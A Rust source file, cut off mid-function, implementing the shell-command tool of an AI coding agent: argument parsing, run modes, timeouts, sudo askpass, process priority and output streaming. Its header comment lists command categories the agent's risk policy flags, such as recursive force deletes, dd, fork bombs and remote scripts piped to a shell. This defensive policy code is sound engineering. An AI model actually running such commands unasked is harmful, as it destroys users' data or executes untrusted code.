//! `bash` — run a shell command in the working directory until it exits, reaches the
//! 20-second foreground promotion gate (`PromotedForeground`), reaches
//! `[tools.bash] max_timeout_secs` (default 3600s), or is stopped/cancelled.
//! Live stdout/stderr is forwarded through [`ToolContext::progress`]. There is no
//! per-call `timeout` argument: the model does not choose a wait budget.
//!
//! `risk()` is ARG-AWARE: a command is `Risky` only when [`check_destructive_command`]
//! flags it (privilege escalation, recursive force deletes, `find -delete`, `dd`,
//! fork bombs, destructive git, remote-script-piped-to-shell, …); everything else is `Safe`.

use super::bash_log::BackgroundLogWriter;
use super::bash_runtime::{
    classify_task_exit, new_log_rev_channel, new_terminal_channel, now_unix_ms,
    sample_process_vitals_ref, BashRuntimeState, LiveBash, LiveTaskPhase, LogStream, StopOrigin,
};
use super::{err, ok};
use async_trait::async_trait;
use base64::Engine;
use jeikcode_kernel::tool::{
    ProgressSink, RiskLevel, TaskExitReason, TaskKind, Tool, ToolBackgroundMeta, ToolContext,
    ToolExitStatus, ToolResult,
};
use serde::Deserialize;
use serde_json::json;
use std::borrow::Cow;
use std::collections::VecDeque;
use std::sync::atomic::{AtomicBool, AtomicU32, AtomicU64, AtomicU8, AtomicUsize, Ordering};
use std::sync::{Arc, Mutex, RwLock};
use std::time::{Duration, Instant};
use tokio::io::AsyncReadExt;
use tokio::process::Command;

#[cfg(target_os = "windows")]
use std::os::windows::process::CommandExt;

/// Resolves the effective bash timeouts from `~/.jeikcode/config.toml` (or workspace config),
/// falling back to defaults if config cannot be loaded.
pub(crate) fn resolve_bash_timeout_config() -> jeikcode_config::config::BashToolConfig {
    let default_path = jeikcode_config::config::Config::default_path();
    if default_path.is_file() {
        if let Ok(cfg) = jeikcode_config::config::Config::load(&default_path) {
            return cfg.tools.bash;
        }
    }
    jeikcode_config::config::BashToolConfig::default()
}

/// Hard wall-clock seconds for any tool that waits on a spawned command
/// (`bash`, `git clone`, `web_fetch` curl fallback, `parallel_edit` build probe).
/// Also the ceiling for user `!cmd` / `run_shell`.
pub fn command_max_timeout_secs() -> u64 {
    resolve_bash_timeout_config().max_timeout_secs.max(1)
}

/// 当前生效的 Bash 进程唤醒阶梯（秒）：`[转后台阈值, 首次巡检, 封顶巡检]`。
pub fn command_wakeup_ladder_secs() -> [u64; 3] {
    resolve_bash_timeout_config().normalized_wakeup_ladder()
}

#[derive(Clone, Default)]
pub struct BashTool {
    runtime: Option<Arc<BashRuntimeState>>,
    context_window: Option<Arc<AtomicU32>>,
}

/// Backward-compatible value constructor for historical `BashTool` call sites.
/// Runtime assembly should use [`BashTool::with_runtime_state_and_context_window`] instead.
#[allow(non_upper_case_globals)]
pub const BashTool: BashTool = BashTool {
    runtime: None,
    context_window: None,
};

/// 单个流在内存中的最大捕获字节上限（32MB）。超过时截断丢弃后续输出，防止 OOM 换页风暴（Swap Storm）导致系统磁盘与网络假死
const MAX_STREAM_CAPTURE_BYTES: usize = 32 * 1024 * 1024;
/// 默认前台转后台阈值（秒）；实际生效值来自 `[tools.bash] wakeup_ladder_secs[0]`。
const FOREGROUND_PROMOTE_SECS: u64 = 20;
/// service / handoff / pty 启动观察窗口（秒）。
const STARTUP_OBSERVATION_SECS: u64 = 3;

#[inline]
fn extend_capped(cap: &mut Vec<u8>, chunk: &[u8], max_bytes: usize) {
    if cap.len() >= max_bytes {
        return;
    }
    let take = chunk.len().min(max_bytes.saturating_sub(cap.len()));
    cap.extend_from_slice(&chunk[..take]);
    if cap.len() >= max_bytes {
        cap.extend_from_slice(b"\n[output truncated: stream buffer limit (32MB) reached to prevent OOM/system thrashing]\n");
    }
}

impl BashTool {
    pub fn with_runtime_state(runtime: Arc<BashRuntimeState>) -> Self {
        Self {
            runtime: Some(runtime),
            context_window: None,
        }
    }

    /// 注入共享 `BashRuntimeState` 与实时模型上下文窗口句柄，供 20s 升后台预算自适应计算。
    pub fn with_runtime_state_and_context_window(
        runtime: Arc<BashRuntimeState>,
        context_window: Option<Arc<AtomicU32>>,
    ) -> Self {
        Self {
            runtime: Some(runtime),
            context_window,
        }
    }

    fn runtime_state(&self) -> Arc<BashRuntimeState> {
        self.runtime
            .clone()
            .unwrap_or_else(|| Arc::new(BashRuntimeState::new()))
    }

    fn current_context_window(&self) -> u32 {
        self.context_window
            .as_ref()
            .map(|w| w.load(Ordering::Relaxed))
            .unwrap_or(128_000)
    }
}

#[derive(Default, Deserialize)]
struct Args {
    #[serde(
        default,
        alias = "Command",
        alias = "CommandLine",
        alias = "commandline",
        alias = "commandLine"
    )]
    command: String,
    #[serde(
        default,
        alias = "workdir",
        alias = "working_dir",
        alias = "workingDirectory"
    )]
    cwd: Option<String>,
    #[serde(default)]
    shell: ShellMode,
    #[serde(default)]
    run_mode: Option<RunMode>,
    /// Backward-compatible alias for sessions/old callers that still send
    /// `background`; the canonical schema only advertises `run_mode`.
    #[serde(default)]
    background: Option<bool>,
    /// Legacy hidden field: old callers may still send `pty=true`; canonical
    /// schema exposes `run_mode="pty"` instead.
    #[serde(default)]
    pty: bool,
}

#[derive(Clone, Copy, Debug, Default, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "snake_case")]
enum RunMode {
    #[default]
    OneShot,
    Service,
    Handoff,
    Pty,
}

impl Args {
    /// Returns the normalized mode plus whether legacy `handoff + pty=true`
    /// should start in user-takeover state.
    fn effective_run_mode(&self) -> Result<(RunMode, bool), String> {
        let mut mode = match (self.run_mode, self.background) {
            (Some(mode), None) => mode,
            (Some(RunMode::OneShot), Some(true))
            | (Some(RunMode::Service), Some(false))
            | (Some(RunMode::Handoff), Some(_))
            | (Some(RunMode::Pty), Some(_)) => {
                return Err(
                    "conflicting `run_mode` and legacy `background` arguments; use only `run_mode`"
                        .to_string(),
                );
            }
            (Some(mode), Some(_)) => mode,
            (None, Some(true)) => RunMode::Service,
            (None, _) => RunMode::OneShot,
        };
        let mut initial_user_takeover = false;
        if self.pty {
            match mode {
                RunMode::Pty => {}
                RunMode::Handoff => {
                    mode = RunMode::Pty;
                    initial_user_takeover = true;
                }
                RunMode::Service | RunMode::OneShot => {
                    mode = RunMode::Pty;
                }
            }
        }
        Ok((mode, initial_user_takeover))
    }
}

fn parse_args(args: &str) -> Result<Args, serde_json::Error> {
    serde_json::from_str(args)
}

#[derive(Clone, Copy, Debug, Default, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "snake_case")]
enum ShellMode {
    #[default]
    Default,
    Powershell,
    Cmd,
}

fn command_for_policy(args: &Args) -> Cow<'_, str> {
    match args.shell {
        ShellMode::Default => Cow::Borrowed(&args.command),
        ShellMode::Powershell => Cow::Owned(format!("powershell -Command {}", args.command)),
        ShellMode::Cmd => Cow::Owned(format!("cmd.exe /C {}", args.command)),
    }
}

#[async_trait]
impl Tool for BashTool {
    fn name(&self) -> &str {
        crate::shell_names::SHELL_TOOL_NAME
    }
    fn aliases(&self) -> &'static [&'static str] {
        crate::shell_names::SHELL_TOOL_ALIASES
    }
    fn description(&self) -> &str {
        // Only advertise interactive password support when the askpass helper is
        // actually wired (Unix interactive TUI); off elsewhere (webui/headless/
        // Windows) so the model isn't told about a prompt that can't appear.
        #[cfg(unix)]
        let askpass_active = crate::askpass::current_env().is_some();
        #[cfg(not(unix))]
        let askpass_active = false;
        shell_tool_description(
            cfg!(target_os = "windows"),
            windows_bash_active(),
            askpass_active,
        )
    }
    fn parameters_schema(&self) -> serde_json::Value {
        let shell_values = if cfg!(target_os = "windows") {
            json!(["default", "powershell", "cmd"])
        } else {
            json!(["default", "powershell"])
        };
        json!({
            "type": "object",
            "properties": {
                "command": { "type": "string", "description": "The command in the selected shell's native syntax." },
                "cwd": {
                    "type": "string",
                    "description": "Optional working directory (relative or absolute; defaults to the workspace root)."
                },
                "shell": {
                    "type": "string",
                    "enum": shell_values,
                    "default": "default",
                    "description": "Optional interpreter override. `default` uses the platform shell (Git Bash/MSYS2 on Windows, /bin/sh on POSIX). On Windows, `powershell` runs PowerShell natively (do not nest `pwsh`/`powershell` in the default shell); `cmd` runs cmd.exe."
                },
                "run_mode": {
                    "type": "string",
                    "enum": ["one_shot", "service", "handoff", "pty"],
                    "default": "one_shot",
                    "description": "Lifetime and interaction intent. 'one_shot' (default): normal command, runs in the foreground; long-running commands are automatically moved to the background and periodically send progress/completion notifications. 'service': suitable for long-lived processes (dev/mock servers, watchers, workers, daemons); non-interactive resident background, not for builds, log streams, or interactive terminals. 'handoff': ONLY when a non-PTY program cannot be completed automatically through CLI/silent flags and requires user manual interaction/authorization (e.g. a GUI installer wizard, UAC prompt, or device confirmation that can only be operated manually by the user). 'pty': persistent PTY terminal that accepts input. When either interactive or non-interactive execution works, prefer direct non-interactive CLI commands (e.g. one-shot SSH commands or scripts); use 'pty' ONLY when non-interactive execution is not viable (e.g. interactive programs, interactive scripts, or prompting users for keys/secrets). Can be automated by you via CLI or receive input directly from the user."
                },
                "summary": {
                    "type": "string",
                    "description": "One sentence in the language used by the user, describing the purpose of running this command."
                }
            },
            "required": ["command"]
        })
    }
    fn risk(&self, args: &str) -> RiskLevel {
        // Parse the command out of args; a parse failure is conservatively Risky.
        match parse_args(args) {
            Ok(a) => {
                if check_destructive_command(&command_for_policy(&a)).is_some() {
                    RiskLevel::Risky
                } else {
                    RiskLevel::Safe
                }
            }
            Err(_) => RiskLevel::Risky,
        }
    }
    /// "Always allow" scope: the NORMALIZED command (comments stripped, whitespace collapsed),
    /// keeping the DEFAULT per-command scope. Every bash approval is for a destructive command
    /// (see `risk`), so a command-family prefix (`rm *`) would over-approve — per-command is
    /// deliberate. Normalizing means a cosmetic re-emit of the SAME command (changed trailing
    /// `# comment`, added whitespace) keeps the grant instead of re-prompting every turn.
    fn always_grant_scope(&self, args: &str) -> String {
        match parse_args(args) {
            Ok(a) => match a.shell {
                ShellMode::Default => normalize_command_for_grant(&a.command),
                ShellMode::Powershell => {
                    format!("powershell:{}", normalize_command_for_grant(&a.command))
                }
                ShellMode::Cmd => format!("cmd:{}", normalize_command_for_grant(&a.command)),
            },
            Err(_) => args.to_string(),
        }
    }
    /// Non-destructive bash may overlap so a batch of compiles/tests streams
    /// independently and the first to finish can show done while others run.
    /// Destructive commands still take the write lock. Parse failure is not parallel-safe.
    fn parallel_safe(&self, args: &str) -> bool {
        match parse_args(args) {
            Ok(a) => check_destructive_command(&command_for_policy(&a)).is_none(),
            Err(_) => false,
        }
    }
    fn is_terminal_wave(&self, _args: &str) -> bool {
        true
    }
    fn execution_priority(&self, _args: &str) -> i32 {
        -1
    }
    fn require_prior_success(&self, _args: &str) -> bool {
        false
    }
    async fn execute(&self, args: &str, ctx: &ToolContext) -> ToolResult {
        let runtime = self.runtime_state();
        let a: Args = match parse_args(args) {
            Ok(a) if !a.command.trim().is_empty() => a,
            Ok(_) => {
                return err(
                    "run_command: 'command' argument is required and cannot be empty. Please provide the shell command to execute in the 'command' field.".to_string(),
                );
            }
            Err(e) => {
                return err(format!(
                    "run_command: invalid arguments: {e}. Expected {{\"command\":\"<shell command>\"}}."
                ));
            }
        };
        let (run_mode, initial_user_takeover) = match a.effective_run_mode() {
            Ok(mode) => mode,
            Err(reason) => return err(format!("run_command: {reason}")),
        };
        let is_service = matches!(run_mode, RunMode::Service | RunMode::Handoff | RunMode::Pty);
        let spawn_kind = if run_mode == RunMode::Handoff {
            TaskKind::UserHandoff
        } else {
            TaskKind::DetachedService
        };
        let bash_cfg = resolve_bash_timeout_config();
        #[cfg(test)]
        let max_timeout = test_max_timeout_secs()
            .unwrap_or(bash_cfg.max_timeout_secs)
            .max(1);
        #[cfg(not(test))]
        let max_timeout = bash_cfg.max_timeout_secs.max(1);

        if run_mode != RunMode::Pty {
            if let Some(reason) = check_interactive_command(&a.command) {
                return err(reason);
            }
        }

        let original_command = a.command.clone();
        // macOS sudo (and some Linux configs) needs explicit `-A` to use SUDO_ASKPASS —
        // rewrite `sudo` → `sudo -A` so a plain `sudo` pops our password modal. Only when
        // the askpass helper is actually active; off Windows the command is untouched.
        #[cfg(unix)]
        let effective_command = if crate::askpass::current_env().is_some() {
            rewrite_sudo_for_askpass(&a.command)
        } else {
            a.command.clone()
        };
        #[cfg(not(unix))]
        let effective_command = a.command.clone();
        let effective_command = crate::process_utils::rewrite_rg_if_missing(&effective_command);
        let effective_command = match a.shell {
            ShellMode::Cmd | ShellMode::Powershell => effective_command,
            ShellMode::Default => {
                crate::process_utils::rewrite_unquoted_windows_paths(&effective_command)
            }
        };
        let (effective_cwd, cwd_advisory) =
            match a.cwd.as_deref().map(|s| s.trim().replace('\\', "/")) {
                Some(trimmed) if !trimmed.is_empty() => {
                    let resolved = super::resolve_path(&trimmed, &ctx.working_dir);
                    let meta = match tokio::fs::metadata(&resolved).await {
                        Ok(m) => m,
                        Err(_) => {
                            let hint = super::not_found_hint(&resolved, &ctx.working_dir).await;
                            return err(format!(
                                "bash: working directory not found: '{}'{hint}",
                                trimmed
                            ));
                        }
                    };
                    if !meta.is_dir() {
                        return err(format!(
                            "bash: cwd must be a directory, but '{}' is a file",
                            trimmed
                        ));
                    }
                    let advisory = if !resolved.starts_with(&ctx.working_dir) {
                        Some(format!(
                        "[advisory] Command executed in external directory outside workspace: {}\n",
                        resolved.display()
                    ))
                    } else {
                        None
                    };
                    (resolved, advisory)
                }
                _ => {
                    let meta = match tokio::fs::metadata(&ctx.working_dir).await {
                        Ok(m) => m,
                        Err(_) => {
                            return err(format!(
                                "bash: working directory not found: '{}'",
                                crate::pathnorm::to_display(&ctx.working_dir)
                            ));
                        }
                    };
                    if !meta.is_dir() {
                        return err(format!(
                            "bash: cwd must be a directory, but '{}' is not a directory",
                            crate::pathnorm::to_display(&ctx.working_dir)
                        ));
                    }
                    (ctx.working_dir.clone(), None)
                }
            };
        let cwd = effective_cwd.clone();
        let rewritten_command = effective_command.clone();
        let advisory_note = cwd_advisory.clone();
        let annotate =
            move |r: jeikcode_kernel::tool::ToolResult| -> jeikcode_kernel::tool::ToolResult {
                let mut r =
                    annotate_platform_failure(r, &cwd, &original_command, &rewritten_command);
                if let Some(ref adv) = advisory_note {
                    if !r.is_error {
                        r.content = format!("{adv}{}", r.content);
                    }
                }
                r
            };

        if is_service {
            // A turn-level cancel that arrived before spawn must not create a
            // process after the user already stopped the turn.
            if ctx.cancel.is_cancelled() {
                return annotate(err(
                    "bash: cancelled before service process started.".to_string()
                ));
            }
            let running = runtime.active_background_tasks();
            if let Some(existing) = running
                .iter()
                .find(|t| t.command.trim() == effective_command.trim())
            {
                return annotate(err(format!(
                    "bash: a service task with the exact same command is already running (`{}`). \
                     If you want to restart it, stop the existing process first.",
                    existing.command
                )));
            }
        }

        let (mut cmd, temp_script_guard) =
            match build_command_with_temp(&effective_command, a.shell, run_mode != RunMode::Pty) {
                Ok(pair) => pair,
                Err(reason) => return annotate(err(reason)),
            };
        if run_mode == RunMode::Pty {
            #[cfg(unix)]
            crate::process_utils::apply_utf8_locale_env(&mut cmd);
            crate::process_utils::apply_enriched_path_env(&mut cmd);
            #[cfg(windows)]
            {
                cmd.env("PYTHONUTF8", "1");
                cmd.env("PYTHONIOENCODING", "utf-8");
                cmd.env("PYTHONUNBUFFERED", "1");
            }
            cmd.current_dir(&effective_cwd);
            let builder =
                build_pty_command_builder(&effective_command, a.shell, &effective_cwd, &cmd);
            let session_id = runtime.session_id().unwrap_or_else(|| {
                std::env::var("JEIKCODE_SESSION_ID").unwrap_or_else(|_| "default".to_string())
            });
            let result = launch_pty_background(
                Arc::clone(&runtime),
                session_id,
                spawn_kind,
                effective_command.clone(),
                effective_cwd.clone(),
                STARTUP_OBSERVATION_SECS,
                builder,
                ctx,
                self.current_context_window(),
                initial_user_takeover,
            )
            .await;
            return annotate(result);
        }
        #[cfg(unix)]
        crate::process_utils::apply_utf8_locale_env(&mut cmd);
        crate::process_utils::apply_enriched_path_env(&mut cmd);
        crate::process_utils::apply_noninteractive_cli_env(&mut cmd);
        // Windows GBK locale (CP936): a Python child the model runs (python -c, scripts)
        // defaults its `subprocess` text pipes AND stdio to the console code page, so reading
        // UTF-8 output with the GBK codec dies with UnicodeDecodeError (#876). `PYTHONUTF8=1`
        // (PEP 540) flips `locale.getpreferredencoding()` to utf-8 — which is what `subprocess`
        // text pipes use — so that case stops crashing; `PYTHONIOENCODING` only covers Python's
        // OWN stdio (not child pipes), kept as belt-and-suspenders. Set HERE (not in
        // build_command) so it covers BOTH the cmd.exe and the Git Bash shells. Mirrors
        // JeikCode's own decode_output UTF-8-first policy.
        //
        // KNOWN TRADEOFFS (this is a mitigation, not a complete fix — env vars can't do better):
        //   1. NOT fixed: TRULY binary output. `0x80` is invalid in utf-8 too, so a text-mode
        //      pipe over real binary still crashes — just with a utf-8 codec error. The real
        //      fix there is the model using bytes mode / `errors=` (its code, not ours).
        //   2. MIRROR REGRESSION: the SAME locale flip changes `open()`'s default encoding from
        //      GBK to utf-8, so `open('gbk_file.txt')` WITHOUT an explicit `encoding=` now fails
        //      on a GBK-encoded file (it worked before). `open()` and `subprocess` share
        //      `locale.getpreferredencoding()`, so no env can fix the pipe case without moving
        //      this one — they cannot be decoupled. Accepted because modern files/output are
        //      predominantly utf-8; the model can pass `encoding='gbk'` for legacy files.
        #[cfg(windows)]
        {
            cmd.env("PYTHONUTF8", "1");
            cmd.env("PYTHONIOENCODING", "utf-8");
            cmd.env("PYTHONUNBUFFERED", "1");
        }
        // Detach from the TUI's console on Windows (CREATE_NO_WINDOW |
        // DETACHED_PROCESS). CREATE_NO_WINDOW alone still lets a TUI child
        // inherit CONOUT$ and steal raw mode / home the caret. Unix uses
        // setsid + TIOCNOTTY just below. No-op off Windows.
        crate::process_utils::detach_from_console(&mut cmd);
        cmd.current_dir(&effective_cwd)
            .stdin(std::process::Stdio::null())
            .stdout(std::process::Stdio::piped())
            .stderr(std::process::Stdio::piped())
            .kill_on_drop(true); // cancel / hard-cap drop SIGKILLs the child

        // Unix only: detach from controlling tty (setsid) so sudo/ssh don't fight the TUI
        // for /dev/tty, and inject the askpass env vars so they use our password prompt.
        #[cfg(unix)]
        {
            if let Some(env) = crate::askpass::current_env() {
                apply_askpass_env(&mut cmd, env);
            }
            // setsid() + TIOCNOTTY: drop the controlling tty so a pager / `read`
            // / `systemctl status` cannot wait on /dev/tty of the TUI when setsid
            // fails (already a session leader). Failure of either call is harmless.
            unsafe {
                cmd.pre_exec(|| {
                    // SAFETY(pre_exec): runs in the forked child before exec —
                    // async-signal-safe libc ONLY. No allocation, locks, panics,
                    // or non-reentrant calls, or the child can deadlock.
                    extern "C" {
                        fn setsid() -> i32;
                        fn open(path: *const i8, oflag: i32, ...) -> i32;
                        fn close(fd: i32) -> i32;
                        fn ioctl(fd: i32, request: u64, ...) -> i32;
                        fn nice(inc: i32) -> i32;
                    }
                    setsid();
                    // 降低调度优先级（nice +10），确保重计算/多线程编译等高耗任务不会饿死系统 sshd、内核中断和网关服务
                    nice(10);
                    #[cfg(target_os = "linux")]
                    {
                        extern "C" {
                            fn syscall(num: i64, ...) -> i64;
                        }
                        // Linux ioprio_set: 将 I/O 调度优先级设为 Best-Effort 最低级 (class 2, priority 7)，
                        // 避免密集磁盘读写（如 grep、find、编译）将内核 I/O 调度队列塞满导致 sshd/网络通信被推迟
                        #[cfg(target_arch = "x86_64")]
                        const NR_IOPRIO_SET: i64 = 251;
                        #[cfg(target_arch = "aarch64")]
                        const NR_IOPRIO_SET: i64 = 30;
                        #[cfg(any(target_arch = "x86_64", target_arch = "aarch64"))]
                        syscall(NR_IOPRIO_SET, 1, 0, (2 << 13) | 7);
                    }
                    #[cfg(target_os = "macos")]
                    {
                        extern "C" {
                            fn setiopolicy_np(iotype: i32, scope: i32, policy: i32) -> i32;
                        }
                        // macOS Darwin I/O 策略：IOPOL_TYPE_DISK = 0, IOPOL_SCOPE_PROCESS = 0, IOPOL_THROTTLE = 3
                        // 强制将子进程的 APFS/磁盘 I/O 降为后台节流级别，避免对主进程、网络和 SSH 终端产生 I/O 竞争
                        setiopolicy_np(0, 0, 3);
                    }
                    const O_RDWR: i32 = 2;
                    #[cfg(target_os = "macos")]
                    const TIOCNOTTY: u64 = 0x20007471;
                    #[cfg(not(target_os = "macos"))]
                    const TIOCNOTTY: u64 = 0x5422;
                    let tty_fd = open(b"/dev/tty\0".as_ptr() as *const i8, O_RDWR);
                    if tty_fd >= 0 {
                        ioctl(tty_fd, TIOCNOTTY);
                        close(tty_fd);
                    }
                    Ok(())
                });
            }
        }

        let child = match cmd.spawn() {
            Ok(c) => c,
            Err(e) => return annotate(err(format!("bash: failed to spawn shell: {e}"))),
        };
        // Reap the WHOLE shell process tree (mvn → java, pipeline sub-shells,
        // busybox applets) on cancel / hard-cap — not just the direct child.
        #[cfg(windows)]
        let job_guard =
            crate::process_utils::assign_child_to_kill_on_close_job(&child).map(Arc::new);
        #[cfg(windows)]
        if run_mode == RunMode::Handoff {
            if let Some(job) = job_guard.as_ref() {
                job.disarm_kill_on_close();
            }
        }
        #[cfg(windows)]
        let mut child = child;
        #[cfg(not(target_os = "windows"))]
        let mut child = PgroupChild::new(child);
        let child_pid = child.id();
        let mut stdout = match child.stdout.take() {
            Some(pipe) => pipe,
            None => return annotate(err("bash: failed to capture stdout".to_string())),
        };
        let mut stderr = match child.stderr.take() {
            Some(pipe) => pipe,
            None => return annotate(err("bash: failed to capture stderr".to_string())),
        };

        let progress = ctx.progress.clone();
        let live_sent = Arc::new(AtomicUsize::new(0));
        let stdout_cap = Arc::new(Mutex::new(Vec::new()));
        let stderr_cap = Arc::new(Mutex::new(Vec::new()));
        let last_byte = Arc::new(Mutex::new(Instant::now()));
        let child_pid_val = child_pid.unwrap_or(0);
        let session_id = runtime.session_id().unwrap_or_else(|| {
            std::env::var("JEIKCODE_SESSION_ID").unwrap_or_else(|_| "default".to_string())
        });
        let task_id = format!("job_{}", &uuid::Uuid::new_v4().simple().to_string()[..8]);
        let started = Instant::now();
        let started_at_ms = now_unix_ms();
        let hard_deadline = started + Duration::from_secs(max_timeout);
        let live = Arc::new(LiveBash {
            task_id: task_id.clone(),
            pid: child_pid_val,
            session_id: session_id.clone(),
            command: effective_command.clone(),
            phase: Mutex::new(LiveTaskPhase::ForegroundInitial),
            log_path: RwLock::new(None),
            total_lines_emitted: AtomicU64::new(0),
            last_reported_line: AtomicU64::new(0),
            hard_limit_secs: max_timeout,
            started_at_ms,
            stop_origin: AtomicU8::new(0),
            timed_out: AtomicBool::new(false),
            started_at: started,
            kill: tokio_util::sync::CancellationToken::new(),
            early_promote: tokio_util::sync::CancellationToken::new(),
            progress: progress.clone(),
            ring_buffer: Arc::new(Mutex::new(VecDeque::new())),
            terminal_tx: new_terminal_channel(),
            log_rev_tx: new_log_rev_channel(),
            stdout_log_pending: std::sync::Mutex::new(String::new()),
            stderr_log_pending: std::sync::Mutex::new(String::new()),
        });
        runtime.register_live_bash(live.clone());
        #[cfg(windows)]
        if let (Some(pid), Some(ref job)) = (child_pid, &job_guard) {
            runtime.attach_job_handle(pid, job);
        }

        let mut stdout_done = false;
        let mut stderr_done = false;
        let mut stdout_decode = Vec::new();
        let mut stderr_decode = Vec::new();
        let mut out_buf = vec![0u8; 65536];
        let mut err_buf = vec![0u8; 65536];

        let snapshot = || {
            let out = stdout_cap.lock().unwrap_or_else(|e| e.into_inner()).clone();
            let errb = stderr_cap.lock().unwrap_or_else(|e| e.into_inner()).clone();
            (out, errb)
        };
        let has_output = || {
            !stdout_cap
                .lock()
                .unwrap_or_else(|e| e.into_inner())
                .is_empty()
                || !stderr_cap
                    .lock()
                    .unwrap_or_else(|e| e.into_inner())
                    .is_empty()
        };

        if is_service && !runtime.is_child_isolated() {
            let observation_secs = STARTUP_OBSERVATION_SECS.max(1);
            let observation_deadline = Instant::now() + Duration::from_secs(observation_secs);
            let mut startup_observation_cancelled = false;

            while Instant::now() < observation_deadline {
                tokio::select! {
                    biased;
                    _ = ctx.cancel.cancelled() => {
                        startup_observation_cancelled = true;
                        break;
                    }
                    _ = live.kill.cancelled() => {
                        live.claim_stop_origin(StopOrigin::User);
                        live.mark_draining_exit();
                        #[cfg(windows)]
                        crate::process_utils::kill_windows_tree_ref(job_guard.as_deref(), child_pid);
                        #[cfg(not(target_os = "windows"))]
                        if let Some(pgid) = child_pid {
                            unsafe { killpg(pgid as i32, SIGKILL) };
                        }
                        let mut pipe_ctx = PipeDrainCtx {
                            stdout: &mut stdout,
                            stderr: &mut stderr,
                            stdout_done: &mut stdout_done,
                            stderr_done: &mut stderr_done,
                            stdout_decode: &mut stdout_decode,
                            stderr_decode: &mut stderr_decode,
                            stdout_cap: Some(&stdout_cap),
                            stderr_cap: Some(&stderr_cap),
                            live: &live,
                            bg_writer: None,
                            progress: Some(&progress),
                            live_sent: Some(&live_sent),
                        };
                        drain_pipes(&mut pipe_ctx).await;
                        runtime.unregister_live_bash(child_pid_val);
                        let (out, errb) = snapshot();
                        return annotate(with_exit_status(
                            err(with_note(&out, &errb, "bash: task was terminated.")),
                            killed_exit_status(),
                        ));
                    }
                    status = child.wait() => {
                        #[cfg(not(target_os = "windows"))]
                        {
                            child.terminated = true;
                        }
                        #[cfg(target_os = "windows")]
                        if let Some(job) = job_guard.as_ref() {
                            job.terminate_background_helpers();
                            job.disarm_kill_on_close();
                        }
                        live.mark_draining_exit();
                        let mut pipe_ctx = PipeDrainCtx {
                            stdout: &mut stdout,
                            stderr: &mut stderr,
                            stdout_done: &mut stdout_done,
                            stderr_done: &mut stderr_done,
                            stdout_decode: &mut stdout_decode,
                            stderr_decode: &mut stderr_decode,
                            stdout_cap: Some(&stdout_cap),
                            stderr_cap: Some(&stderr_cap),
                            live: &live,
                            bg_writer: None,
                            progress: Some(&progress),
                            live_sent: Some(&live_sent),
                        };
                        drain_pipes(&mut pipe_ctx).await;
                        runtime.unregister_live_bash(child_pid_val);
                        let (out, errb) = snapshot();
                        return annotate(match status {
                            Ok(st) if st.success() => with_exit_status(
                                ok(format_streams(&out, &errb, Some((true, st.code())), false)),
                                tool_exit_status(&st),
                            ),
                            Ok(st) => with_exit_status(
                                err(format!(
                                    "bash: service command failed during startup (exit code: {:?}):\n{}",
                                    st.code(),
                                    format_streams(&out, &errb, Some((false, st.code())), false)
                                )),
                                tool_exit_status(&st),
                            ),
                            Err(e) => err(format!("bash: error running command: {e}")),
                        });
                    }
                    n = stdout.read(&mut out_buf), if !stdout_done => {
                        match n {
                            Ok(0) => stdout_done = true,
                            Ok(n) => {
                                *last_byte.lock().unwrap_or_else(|e| e.into_inner()) = Instant::now();
                                extend_capped(
                                    &mut *stdout_cap.lock().unwrap_or_else(|e| e.into_inner()),
                                    &out_buf[..n],
                                    MAX_STREAM_CAPTURE_BYTES,
                                );
                                if let Some(chunk) = decode_stream_chunk(&mut stdout_decode, &out_buf[..n], false) {
                                    emit_live_chunk(&progress, live_sent.as_ref(), &chunk);
                                    live.push_log_chunk(LogStream::Stdout, &chunk);
                                }
                            }
                            Err(_) => stdout_done = true,
                        }
                    }
                    n = stderr.read(&mut err_buf), if !stderr_done => {
                        match n {
                            Ok(0) => stderr_done = true,
                            Ok(n) => {
                                *last_byte.lock().unwrap_or_else(|e| e.into_inner()) = Instant::now();
                                extend_capped(
                                    &mut *stderr_cap.lock().unwrap_or_else(|e| e.into_inner()),
                                    &err_buf[..n],
                                    MAX_STREAM_CAPTURE_BYTES,
                                );
                                if let Some(chunk) = decode_stream_chunk(&mut stderr_decode, &err_buf[..n], false) {
                                    emit_live_chunk(&progress, live_sent.as_ref(), &chunk);
                                    live.push_log_chunk(LogStream::Stderr, &chunk);
                                }
                            }
                            Err(_) => stderr_done = true,
                        }
                    }
                    _ = tokio::time::sleep(observation_deadline.saturating_duration_since(Instant::now())) => {
                        break;
                    }
                }
            }

            let (init_out, init_err) = snapshot();
            let initial_output = format_streams(&init_out, &init_err, None, false);
            // The startup observation output is already returned to the model in
            // this tool response; seed the incremental cursor so the terminal
            // tail only reports lines emitted after detaching.
            live.seed_reported_cursor();

            let pid_num = child_pid.unwrap_or(0);
            let bg_writer = if startup_observation_cancelled {
                None
            } else {
                tokio::time::timeout(
                    Duration::from_secs(1),
                    BackgroundLogWriter::create(&session_id, pid_num, &initial_output),
                )
                .await
                .ok()
                .and_then(|r| r.ok())
            };
            let bg_log_path_display = bg_writer
                .as_ref()
                .map(|w| w.path_display())
                .unwrap_or_else(|| format!("jeikcode-back-{session_id}-{pid_num}.log"));
            let coord_opt = runtime.coordinator();
            let _gate = coord_opt.as_ref().map(|c| c.enter_promotion_gate());
            live.promote_to_background(spawn_kind, &bg_log_path_display);
            if let Some(ref coord) = coord_opt {
                coord.register_task(jeikcode_kernel::task_coordinator::TrackedTaskEntry {
                    task_id: task_id.clone(),
                    kind: spawn_kind,
                    pty: false,
                    state: jeikcode_kernel::task_coordinator::LiveState::Running,
                    command: effective_command.clone(),
                    pid: pid_num,
                    log_path: Some(bg_log_path_display.clone()),
                    hard_limit_secs: 0,
                    started_at_ms,
                    started_at: started,
                    warning_sent: false,
                    kill: live.kill.clone(),
                });
            }
            drop(_gate);
            #[cfg(feature = "session")]
            if let Some((ledger_path, boot_id)) = runtime.task_ledger_binding() {
                let _ = crate::session::upsert_running_task_at(
                    &ledger_path,
                    crate::session::PersistedRunningTask {
                        daemon_boot_id: boot_id,
                        task_id: task_id.clone(),
                        kind: spawn_kind,
                        command: effective_command.clone(),
                        pid: pid_num,
                        log_path: bg_log_path_display.clone(),
                        started_at_ms,
                        hard_limit_secs: 0,
                    },
                );
            }

            let workloads = collect_workloads(child_pid, startup_observation_cancelled).await;
            let pid_info = match child_pid {
                Some(pid) => render_background_pid_block(pid, &workloads),
                None => "PID: unknown".to_string(),
            };
            let detected_ports = if startup_observation_cancelled {
                Vec::new()
            } else {
                detect_listening_ports_from_output(&initial_output)
